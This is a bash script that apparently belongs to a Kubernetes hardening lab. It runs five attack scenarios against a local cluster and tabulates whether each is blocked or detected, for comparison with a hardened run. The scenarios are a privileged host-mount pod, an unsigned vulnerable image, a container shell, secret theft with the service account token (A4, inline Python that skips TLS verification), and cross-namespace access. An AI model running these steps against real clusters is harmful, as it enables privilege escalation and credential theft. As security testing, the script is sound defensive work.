#!/usr/bin/env bash
# Run attack scenarios A1-A5 against the cluster and record the results.
# Usage: bash scripts/03-run-baseline-attacks.sh [label]
#   label defaults to "baseline"; use "framework" later for the comparison run.
# LAB USE ONLY - targets the local lab cluster.
set -uo pipefail
cd "$(dirname "$0")/.."

LABEL="${1:-baseline}"
STAMP="$(date '+%Y-%m-%d_%H%M')"
OUT="results/${LABEL}-${STAMP}.md"
LOG="results/${LABEL}-${STAMP}.log"
mkdir -p results
: > "$LOG"

ROWS=()
record() { ROWS+=("| $1 | $2 | $3 | $4 |"); }
log() { echo -e "\n===== $* =====" | tee -a "$LOG"; }

APP_POD="$(kubectl -n demo get pod -l app=demo-app -o jsonpath='{.items[0].metadata.name}')"

# ---------- A1: privileged pod with host mount ----------
log "A1 Privileged pod mounting host file system"
if kubectl apply -f attacks/a1-privileged-pod.yaml >>"$LOG" 2>&1 \
   && kubectl -n demo wait --for=condition=Ready pod/a1-privileged --timeout=90s >>"$LOG" 2>&1 \
   && kubectl -n demo exec a1-privileged -- ls /host/etc/hostname >>"$LOG" 2>&1; then
  record "A1 Privileged pod + host mount" "Succeeded (host files readable)" "No" "Pod admitted and ran privileged"
else
  record "A1 Privileged pod + host mount" "Blocked" "-" "See log"
fi

# ---------- A2: deploy an unsigned image with known vulnerabilities ----------
log "A2 Deploy unsigned vulnerable image"
if kubectl apply -f attacks/a2-unsigned-pod.yaml >>"$LOG" 2>&1 \
   && kubectl -n demo wait --for=condition=Ready pod/a2-unsigned --timeout=90s >>"$LOG" 2>&1; then
  record "A2 Unsigned vulnerable image" "Succeeded (demo-app:baseline admitted and running)" "No" "No signature or scan check at deployment"
else
  record "A2 Unsigned vulnerable image" "Blocked" "-" "Rejected at admission - see log"
fi

# ---------- A3: shell inside a running container ----------
log "A3 Interactive shell inside running container"
if kubectl -n demo exec "$APP_POD" -- /bin/sh -c 'id; hostname' >>"$LOG" 2>&1; then
  record "A3 Shell in container" "Succeeded (shell opened)" "No" "No runtime detection in place"
else
  record "A3 Shell in container" "Blocked" "-" "See log"
fi

# ---------- A4: read secrets with service account token ----------
# Uses python3 (present in both the baseline and the hardened image; curl is not).
log "A4 Read secrets with service account token"
A4_OUT="$(kubectl -n demo exec "$APP_POD" -- python3 -c '
import os, ssl, urllib.request
p = "/var/run/secrets/kubernetes.io/serviceaccount/token"
if not os.path.exists(p):
    print("NO_TOKEN_MOUNTED"); raise SystemExit
req = urllib.request.Request("https://kubernetes.default.svc/api/v1/namespaces/demo/secrets",
                             headers={"Authorization": "Bearer " + open(p).read()})
try:
    print(urllib.request.urlopen(req, context=ssl._create_unverified_context(), timeout=5).read().decode())
except Exception as e:
    print("REQUEST_FAILED", e)
' 2>&1)"
echo "$A4_OUT" | head -40 >>"$LOG"
if echo "$A4_OUT" | grep -q '"db-credentials"'; then
  record "A4 Secret theft via SA token" "Succeeded (secrets listed)" "No" "Service account is over-privileged"
elif echo "$A4_OUT" | grep -q NO_TOKEN_MOUNTED; then
  record "A4 Secret theft via SA token" "Blocked" "-" "No service account token mounted"
else
  record "A4 Secret theft via SA token" "Blocked" "-" "API request refused or unreachable - see log"
fi

# ---------- A5: access a service in another namespace ----------
log "A5 Cross-namespace access"
kubectl apply -f attacks/a5-probe-pod.yaml >>"$LOG" 2>&1
kubectl -n attacker wait --for=condition=Ready pod/a5-probe --timeout=90s >>"$LOG" 2>&1
if kubectl -n attacker exec a5-probe -- wget -qO- -T 5 http://demo-app.demo.svc.cluster.local >>"$LOG" 2>&1; then
  record "A5 Cross-namespace access" "Succeeded (service reachable)" "No" "No network policies"
else
  record "A5 Cross-namespace access" "Blocked" "-" "See log"
fi

# ---------- write results table ----------
{
  echo "# Attack results: ${LABEL} (${STAMP})"
  echo
  echo "| Scenario | Result | Detected? | Notes |"
  echo "|---|---|---|---|"
  printf '%s\n' "${ROWS[@]}"
  echo
  echo "Full command output: \`${LOG}\`"
} > "$OUT"

echo
cat "$OUT"
echo
echo "Results written to $OUT"
echo "Run 'bash scripts/99-cleanup-attacks.sh' to remove the attack pods."
